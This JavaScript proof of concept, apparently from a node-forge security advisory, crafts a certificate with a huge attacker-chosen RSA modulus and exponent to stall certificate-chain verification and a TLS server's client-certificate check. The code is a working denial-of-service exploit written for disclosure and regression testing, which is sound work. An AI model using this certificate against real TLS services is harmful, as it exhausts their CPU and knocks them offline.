// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-fmgx-xj44-xhxr
//
// Bhabani Sankar Das (@007bsd)
//
// Regression tests: tests/unit/rsa.js ("should limit RSA public key sizes") and
// tests/unit/tls.js ("server certificate RSA key").
//
// Run: node tests/pocs/ghsa-fmgx-xj44-xhxr.js <bits>   (e.g. 4096, 8192)

// node-forge: certificate signature verification with an attacker-chosen
// RSA key of unbounded modulus and public-exponent size.
// Usage: node poc.js <bits>   (e.g. 4096, 8192)
// Builds a self-signed cert whose RSA key has a <bits>-bit modulus and a
// <bits>-bit public exponent (no private key exists; the signature is junk of
// the right length), then:
//   A) pki.verifyCertificateChain() with an EMPTY CA store
//   B) a forge.tls server with verifyClient:true receiving it as the client
//      certificate (in-process client/server pair, no sockets)
'use strict';
const forge = require('../..');
const pki = forge.pki;
const bits = parseInt(process.argv[2] || '4096', 10);

function hugeCert(bits) {
  const kp = pki.rsa.generateKeyPair({bits: 1024});
  const cert = pki.createCertificate();
  cert.publicKey = kp.publicKey;
  cert.serialNumber = '01';
  cert.validity.notBefore = new Date(Date.now() - 86400e3);
  cert.validity.notAfter = new Date(Date.now() + 365 * 86400e3);
  const name = [{name: 'commonName', value: 'huge-rsa-' + bits}];
  cert.setSubject(name);
  cert.setIssuer(name);
  cert.sign(kp.privateKey, forge.md.sha256.create());
  const BI = forge.jsbn.BigInteger;
  const n = new BI('f'.repeat(bits / 4), 16);   // odd, exactly <bits> bits
  const e = n.subtract(new BI('2'));            // <bits>-bit public exponent
  cert.publicKey = pki.setRsaPublicKey(n, e);
  cert.tbsCertificate = null;                   // re-encode TBS with the new key
  cert.signature = '\x7f' + 'A'.repeat(bits / 8 - 1); // right length, < n
  return pki.certificateToPem(cert);
}

const pem = hugeCert(bits);
console.log('cert: ' + pem.length + ' bytes PEM, n=' + bits + ' bits, e=' + bits + ' bits');

// A) direct API, empty trust store
const cert = pki.certificateFromPem(pem, true);
let t = Date.now(), res;
try {
  res = pki.verifyCertificateChain(pki.createCaStore([]), [cert]);
} catch(e) {
  res = 'rejected: ' + e.message;
}
console.log('A) verifyCertificateChain -> ' + res + ' after ' + (Date.now() - t) + ' ms');

// B) forge.tls server with verifyClient:true
const skp = pki.rsa.generateKeyPair({bits: 2048});
const scert = pki.createCertificate();
scert.publicKey = skp.publicKey;
scert.serialNumber = '02';
scert.validity.notBefore = new Date(Date.now() - 86400e3);
scert.validity.notAfter = new Date(Date.now() + 365 * 86400e3);
scert.setSubject([{name: 'commonName', value: 'server'}]);
scert.setIssuer([{name: 'commonName', value: 'server'}]);
scert.sign(skp.privateKey, forge.md.sha256.create());

let tCert = 0;
const server = forge.tls.createConnection({
  server: true,
  verifyClient: true,
  caStore: [],
  getCertificate: () => pki.certificateToPem(scert),
  getPrivateKey: () => pki.privateKeyToPem(skp.privateKey),
  verify: (c, verified, depth, certs) => {
    console.log('B) server verify callback: verified=' + JSON.stringify(verified) +
      ' after ' + (Date.now() - tCert) + ' ms of server processing');
    return verified;
  },
  tlsDataReady: (c) => {
    const d = c.tlsData.getBytes();
    tCert = Date.now();
    client.process(d);
  },
  dataReady: () => {},
  closed: () => {},
  error: (c, e) => console.log('B) server error: ' + e.message)
});
const client = forge.tls.createConnection({
  server: false,
  verify: () => true,
  getCertificate: () => pem,
  getPrivateKey: () => pki.privateKeyToPem(skp.privateKey), // never reached
  tlsDataReady: (c) => {
    const d = c.tlsData.getBytes();
    tCert = Date.now();
    server.process(d);
  },
  dataReady: () => {},
  closed: () => {},
  error: (c, e) => {}
});
client.handshake();
